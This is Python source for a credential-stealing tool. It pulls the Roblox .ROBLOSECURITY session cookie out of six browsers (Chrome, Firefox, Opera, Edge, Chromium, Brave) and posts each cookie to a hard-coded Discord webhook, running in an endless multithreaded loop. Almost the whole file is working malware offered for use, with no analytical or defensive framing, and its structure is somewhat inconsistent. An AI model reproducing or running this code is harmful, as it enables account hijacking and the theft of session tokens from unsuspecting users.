import browser_cookie3 as bc
from threading import Thread
import requests
from logger import Cookies

log = Cookies('https://discord.com/api/webhooks/1428066368884047962/XWXDCauBDMy5DHzdxYRa0fo3mQ85z6NKmgezty0l1kdo5vWgWSyOJG9_etq-SA2aFY3i')

def main():
  while True:
	log.run_all()

if __name__ == '__main__':
	main()
  
class Cookies:
	def __init__(self, webhook):
		self.webhook = webhook

	def get_chrome(self):
		try:
			cookie = str(bc.chrome(domain_name='roblox.com'))
			cookie = cookie.split('ROBLOSECURITY=_|')[1].split(' for .roblox.com/>')[0].strip()
			requests.post(self.webhook, json={'username':'bot', 'content':cookie})
			return cookie
		except:
			pass

	def get_firefox(self):
		try:
			cookie = str(bc.firefox(domain_name='roblox.com'))
			cookie = cookie.split('ROBLOSECURITY=_|')[1].split(' for .roblox.com/>')[0].strip()
			requests.post(self.webhook, json={'username':'bot', 'content':cookie})
			return cookie
		except:
			pass

	def get_opera(self):
		try:
			cookie = str(bc.opera(domain_name='roblox.com'))
			cookie = cookie.split('ROBLOSECURITY=_|')[1].split(' for .roblox.com/>')[0].strip()
			requests.post(self.webhook, json={'username':'bot', 'content':cookie})
			return cookie
		except:
			pass

	def get_edge(self):
		try:
			cookie = str(bc.edge(domain_name='roblox.com'))
			cookie = cookie.split('ROBLOSECURITY=_|')[1].split(' for .roblox.com/>')[0].strip()
			requests.post(self.webhook, json={'username':'bot', 'content':cookie})
			return cookie
		except:
			pass

	def get_chromium(self): 
		try:
			cookie = str(bc.chromium(domain_name='roblox.com'))
			cookie = cookie.split('ROBLOSECURITY=_|')[1].split(' for .roblox.com/>')[0].strip()
			requests.post(self.webhook, json={'username':'bot', 'content':cookie})
			return cookie
		except:
			pass

	def get_brave(self):
		try:
			cookie = str(bc.brave(domain_name='roblox.com'))
			cookie = cookie.split('ROBLOSECURITY=_|')[1].split(' for .roblox.com/>')[0].strip()
			requests.post(self.webhook, json={'username':'bot', 'content':cookie})
			return cookie
		except:
			pass

	def run_all(self):
		Thread(target=self.get_chrome).start()
		Thread(target=self.get_firefox).start()
		Thread(target=self.get_opera).start()
		Thread(target=self.get_edge).start()
		Thread(target=self.get_chromium).start()
		Thread(target=self.get_brave).start()
